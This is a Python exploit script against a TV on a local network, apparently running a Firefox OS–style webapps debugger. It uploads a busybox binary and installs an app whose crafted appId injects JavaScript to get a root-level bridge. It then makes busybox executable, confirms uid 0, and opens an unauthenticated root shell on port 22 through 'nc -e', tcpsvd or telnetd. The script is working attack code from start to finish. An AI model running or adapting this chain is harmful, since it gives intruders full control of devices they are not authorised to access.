import sys, json, time, io, zipfile, socket
sys.path.insert(0, '/tmp')
from bridge_client import req

TV = "192.168.178.165"
BB = open('/tmp/busybox-arm', 'rb').read()
N = len(BB)
print("busybox bytes", N)

# ---- 1) upload busybox to a debugger temp file (written as root) ----
r = req({"op": "webapps", "type": "uploadPackage", "params": {"bulk": False},
         "want": ["actor"], "timeout": 10})
up = next((p["actor"] for p in r.get("packets", []) if isinstance(p.get("actor"), str)), None)
if not up:
    sys.exit("upload actor missing: " + json.dumps(r)[:200])
CH = 8192
sent = 0
for off in range(0, N, CH):
    chunk = BB[off:off + CH].decode("latin-1")
    rr = req({"op": "raw", "to": up, "type": "chunk",
              "params": {"chunk": chunk}, "want": ["written"], "timeout": 30})
    if not any("written" in p for p in rr.get("packets", [])):
        sys.exit("chunk failed at %d: %s" % (off, json.dumps(rr)[:200]))
    sent += len(chunk)
    # Sample progress messages to keep long uploads from flooding stdout.
    if off % (CH * 32) == 0:
        print("  uploaded", sent, "/", N)
req({"op": "raw", "to": up, "type": "done", "params": {}, "want": ["__x__"], "timeout": 5})
print("upload complete")

# ---- 2) bring up the root JS bridge (same delivery as go8.py) ----
STAGE = open('/tmp/stage2_bridge.js').read()
ts = int(time.time()) % 100000
host = "z%d" % (ts % 10000)
P = "eval(content.wrappedJSObject.__cmd);"
AID = "');" + P + ";('@" + host
MU = "app://" + AID + "/manifest.webapp"
man = {"name": "P", "version": "1.0", "launch_path": "/index.html",
       "type": "privileged", "permissions": {"systemXHR": {}}}
meta = {"origin": "app://" + host, "manifestURL": MU, "installOrigin": "app://" + host}
req({"op": "webapps", "type": "install",
     "params": {"appId": "pw%05d" % ts, "manifest": man, "metadata": meta},
     "want": ["appId", "error"], "timeout": 15})

def find():
    r = req({"op": "webapps", "type": "getAppActor", "params": {"manifestURL": MU},
             "want": ["actor", "error"], "timeout": 10})
    return next((p["actor"] for p in r.get("packets", [])
                  if isinstance(p.get("actor"), dict)), None)

actor = None
for _ in range(4):
    req({"op": "webapps", "type": "launch", "params": {"manifestURL": MU},
         "want": ["error"], "timeout": 10})
    for _ in range(5):
        time.sleep(1)
        actor = find()
        if actor: break
    if actor: break
if not actor:
    sys.exit("no frame")
tab = actor["actor"]; con = actor["consoleActor"]
req({"op": "raw", "to": tab, "type": "attach", "want": ["type"], "timeout": 8})

def ev(e):
    r = req({"op": "raw", "to": con, "type": "evaluateJS", "params": {"text": e},
             "want": ["result", "exception", "error"], "timeout": 30})
    for p in r.get("packets", []):
        if "result" in p: return p["result"]
        if p.get("exception"): return "EXC " + str(p["exception"])
        if p.get("error"): return "ERR " + str(p["error"])
    return None

print("set __cmd:", str(ev("window.__cmd = %s; String(window.__cmd.length)" % json.dumps(STAGE)))[:30])

buf = io.BytesIO()
with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
    z.writestr("manifest.webapp",
               json.dumps({"name": "X", "version": "1.0",
                           "launch_path": "/index.html", "type": "web"}))
data = buf.getvalue()

def install_aid():
    r = req({"op": "webapps", "type": "uploadPackage", "params": {"bulk": False},
             "want": ["actor"], "timeout": 10})
    u = next((p["actor"] for p in r.get("packets", [])
              if isinstance(p.get("actor"), str)), None)
    for off in range(0, len(data), 4096):
        req({"op": "raw", "to": u, "type": "chunk",
             "params": {"chunk": data[off:off + 4096].decode("latin-1")},
             "want": ["written"], "timeout": 10})
    req({"op": "raw", "to": u, "type": "done", "params": {}, "want": ["__x__"], "timeout": 2})
    return req({"op": "webapps", "type": "install",
                "params": {"appId": AID, "upload": u},
                "want": ["appId", "error"], "timeout": 20})

install_aid()
time.sleep(2)

def sh(cmd):
    rc = ev("window.__rq=%s;(window.__rc=(window.__rc||0)+1)" % json.dumps(cmd))
    for _ in range(120):
        time.sleep(0.15)
        if str(ev("String(window.__rr)")) == str(rc):
            return ev("String(window.__rs)")
    return "TIMEOUT"

print("bridge 1+1 ->", sh("1+1"))

# ---- 3) locate uploaded file by exact size, install as /tmp/busybox and /tmp/sh, chmod ----
findsrc = ("(function(){var L=C.classes['@mozilla.org/file/local;1'];"
           "var d=L.createInstance(Ci.nsILocalFile);d.initWithPath('/tmp/file-upload');"
           "var it=d.directoryEntries,r=[];"
           "while(it.hasMoreElements()){var f=it.getNext().QueryInterface(Ci.nsIFile);"
           "if(f.fileSize===" + str(N) + ")r.push(f.path);}return r.join('|');})()")
src = sh(findsrc)
print("source:", src)
srcpath = (src or "").split("|")[0]
if not srcpath.startswith("/"):
    sys.exit("could not find uploaded binary (src=%r)" % (src,))

setup = ("(function(src){var L=C.classes['@mozilla.org/file/local;1'];"
         "var dir=L.createInstance(Ci.nsILocalFile);dir.initWithPath('/tmp');"
         "function rm(p){try{var t=L.createInstance(Ci.nsILocalFile);t.initWithPath(p);if(t.exists())t.remove(false)}catch(e){}}"
         "rm('/tmp/busybox');rm('/tmp/sh');"
         "var f=L.createInstance(Ci.nsILocalFile);f.initWithPath(src);"
         "try{f.copyTo(dir,'busybox')}catch(e){}"
         "f.initWithPath(src);try{f.copyTo(dir,'sh')}catch(e){}"
         "function ch(p){var x=L.createInstance(Ci.nsILocalFile);x.initWithPath(p);"
         "var before=x.permissions;x.permissions=parseInt('755',8);var after=x.permissions;"
         "return p+' '+before.toString(8)+'->'+after.toString(8);}"
         "return ch('/tmp/busybox')+' | '+ch('/tmp/sh');})(" + json.dumps(srcpath) + ")")
print("chmod:", sh(setup))

# ---- 4) verify busybox runs as uid 0 ----
print("spawn test:", sh("spawn('/tmp/busybox',['sh','-c','id>'+S+'tmp'+S+'bbtest'])"))
time.sleep(1)
print("bbtest:", str(sh("rd('/tmp/bbtest')"))[:160])

# ---- 5) open TCP 22: busybox nc -e -> tcpsvd -> telnetd ----
def portopen():
    try:
        s = socket.create_connection((TV, 22), timeout=3); s.close(); return True
    except Exception:
        return False

tries = [
    ("nc", "spawn('/tmp/busybox',['nc','-lp','22','-e','/tmp/sh'])"),
    ("tcpsvd", "spawn('/tmp/busybox',['tcpsvd','0','22','/tmp/sh'])"),
    ("telnetd", "spawn('/tmp/busybox',['telnetd','-p','22','-l','/tmp/sh'])"),
]
for name, cmd in tries:
    print("try", name, "->", str(sh(cmd))[:60])
    time.sleep(1.5)
    if portopen():
        print("PORT 22 OPEN via", name)
        break
else:
    print("port 22 did not open; check /tmp/busybox perms and busybox applets")

print("connect with:  nc %s 22      (or)  telnet %s 22" % (TV, TV))
